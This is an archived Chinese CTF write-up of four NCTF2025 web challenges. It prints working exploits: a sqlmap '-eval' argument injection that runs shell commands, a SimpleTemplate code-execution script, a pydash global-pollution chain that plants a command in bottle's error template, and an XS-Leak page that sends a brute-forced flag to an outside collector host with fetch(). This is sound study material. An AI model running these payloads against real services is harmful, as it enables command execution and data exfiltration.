---
title: NCTF2025
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/nctf2025
published_at: '2025-03-23'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: ENOCH个人wp 一个人打，最终总榜24名 sqlmap 经过反复测试最终得到payload http://127.0.0.1/?a=1 -eval=os=__import__('os');a=os.system('env')
  -v 6 eval可以执行python脚本，由于命令会被分割，选择os
license: 版权归原作者所有
content_hash: sha256:21ce22f901de21ac39914268efe550524ac67c95ba695ba9159a90fbc64eddb9
---

> **原文标题**：NCTF2025
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/nctf2025>
> **发布日期**：2025-03-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-03-23*

更新于
*2025-12-
14*

作者
*ENOCH*

*23~30 分钟*
阅读

> ENOCH个人wp
>
> 一个人打，最终总榜24名

# **sqlmap**

经过反复测试最终得到payload

```
http://127.0.0.1/?a=1 -eval=os=__import__('os');a=os.system('env') -v 6
```

eval可以执行python脚本，由于命令会被分割，选择`os=__import__('os');a=os.system('env')`绕过

效果

```
        ___
       __H__
 ___ ___["]_____ ___ ___  {1.9.3#pip}
|_ -| . ["]     | .'| . |
|___|_  [,]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org
......
[08:39:37] [INFO] testing connection to the target URL
KUBERNETES_PORT=tcp://192.168.0.1:443
KUBERNETES_SERVICE_PORT=443
HOSTNAME=comp-sqlmapmaster-67601380902208059gn8zx
HOME=/root
GPG_KEY=A035C8C19219BA821ECEA86B64E628F8D684696D
PYTHON_SHA256=2a9920c7a0cd236de33644ed980a13cbbc21058bfdc528febb6081575ed73be3
COLUMNS=80
KUBERNETES_PORT_443_TCP_ADDR=192.168.0.1
PATH=/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
......
FLAG=nctf{8148eb3f-2826-40ff-8f6d-102874a74ebd}
NLS_LANG=.AL32UTF8
[08:39:37] [CRITICAL] unable to connect to the target URL ('Connection refused'). sqlmap is going to retry the request(s)
......
```

# **ez_dash**

源码

```python
'''
Hints: Flag在环境变量中
'''
from typing import Optional
import pydash
import bottle
__forbidden_path__=['__annotations__', '__call__', '__class__', '__closure__',
               '__code__', '__defaults__', '__delattr__', '__dict__',
               '__dir__', '__doc__', '__eq__', '__format__',
               '__ge__', '__get__', '__getattribute__',
               '__gt__', '__hash__', '__init__', '__init_subclass__',
               '__kwdefaults__', '__le__', '__lt__', '__module__',
               '__name__', '__ne__', '__new__', '__qualname__',
               '__reduce__', '__reduce_ex__', '__repr__', '__setattr__',
               '__sizeof__', '__str__', '__subclasshook__', '__wrapped__',
               "Optional","func","render",
               ]
__forbidden_name__=[
    "bottle"
]
__forbidden_name__.extend(dir(globals()["__builtins__"]))
​
def setval(name:str, path:str, value:str)-> Optional[bool]:
    if name.find("__")>=0: return False
    for word in __forbidden_name__:
        if name==word:
            return False
    for word in __forbidden_path__:
        if path.find(word)>=0: return False
    obj=globals()[name]
    try:
        pydash.set_(obj,path,value)
    except:
        return False
    return True
​
@bottle.post('/setValue')
def set_value():
    name = bottle.request.query.get('name')
    path=bottle.request.json.get('path')
    if not isinstance(path,str):
        return "no"
    if len(name)>6 or len(path)>32:
        return "no"
    value=bottle.request.json.get('value')
    return "yes" if setval(name, path, value) else "no"
​
@bottle.get('/render')
def render_template():
    path=bottle.request.query.get('path')
    if path.find("{")>=0 or path.find("}")>=0 or path.find(".")>=0:
        return "Hacker"
    return bottle.template(path)
bottle.run(host='0.0.0.0', port=8000)
```

非预期了，因为simpletemplate能通过<%%>执行python代码

```python
import requests
import urllib
from urllib import parse
​
url="http://39.106.16.204:38960"
for i in range(1,100):
    cmd = input()
    a=f"""<% import os;eval("os"+chr(46)+"system('{cmd} > {i}')") %>""".replace(".","\"+chr(46)+\"")
    encoded_b = parse.quote(a)
    re =  requests.get(url+"/render?path="+encoded_b)
    re1 =  requests.get(url+"/render?path="+f"{i}")
    print(re1.text)
```

# **dash2**

修复了非预期，render额外过滤了`<>%_`，而且path长度限制在10以内

先打pydash，把set对于`__globals__`的限制解除

```
setValue?name=pydash
{"path":"helpers.RESTRICTED_KEYS","value":""}
```

然后把`forbidden_name`的限制解除

```
setValue?name=setval
{"path":"__globals__.__forbidden_name__","value":""}
```

然后修改默认的模板路径

```
setValue?name=setval
{"path":"__globals__.bottle.TEMPLATE_PATH","value":"/"}
```

然后修改默认的错误页面模板

```
setValue?name=bottle
{"path":"ERROR_PAGE_TEMPLATE","value":"<%import os;os.system('env > /1')%>"}
```

最后访问`render?path=1`就行了

# **internal_api**

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Exploit</title>
</head>
<body>
    <p>测试</p>
    <script>
        var chars = '}-0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ{';
        var charLen = chars.length;
        var ENDPOINT = "http://127.0.0.1:8000/internal/search?s=";
        var MAX_LENGTH = 50;
​
        function search(leak, charIndex = 0) {
            // 终止条件
            if (leak.includes('}') || leak.length >= MAX_LENGTH) {
                console.log("Final flag: " + leak);
                fetch('http://uuvgn0k0.eyes.sh/leak?' + encodeURIComponent(leak), {
                    method: "POST",
                    mode: "no-cors"
                });
                return;
            }
​
            if (charIndex >= charLen) {
                console.log("No valid character found for: " + leak);
                return; // 无匹配字符，停止
            }
​
            var curChar = chars[charIndex];
            var url = ENDPOINT + leak + curChar;
            console.log("Testing: " + leak + curChar);
​
            var script = document.createElement('script');
            script.onload = () => {
                leak += curChar;
                fetch('http://uuvgn0k0.eyes.sh/leak?' + encodeURIComponent(leak), {
                    method: "POST",
                    mode: "no-cors"
                });
                console.log("Success: " + leak);
                document.body.removeChild(script);
                search(leak, 0); // 从头测试下一位
            };
            script.onerror = () => {
                document.body.removeChild(script);
                search(leak, charIndex + 1); // 测试下一个字符
            };
            script.src = url;
            document.body.appendChild(script);
        }
​
        function exploit() {
            search("nctf{");
        }
​
        exploit();
    </script>
</body>
</html>
```

ai写的，能出flag

接收到：`leak?nctf%7B877cbd83-cbbe-42bb-a74e-f06a400189a7%7D`

> 差一点ak web了，就差一个java题
>
> 可惜没怎么学过java，也没怎么写过，最终没写出来
>
> 要认真研究java了
>
> 跟大佬x1r0z聊了聊，发现他竟然是初中就接触ctf了，羡慕

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

HackTricks学习记录](/archives/hacktricks-study)
[上一篇

TPCTF2025 wp](/archives/tpctf2025-wp)
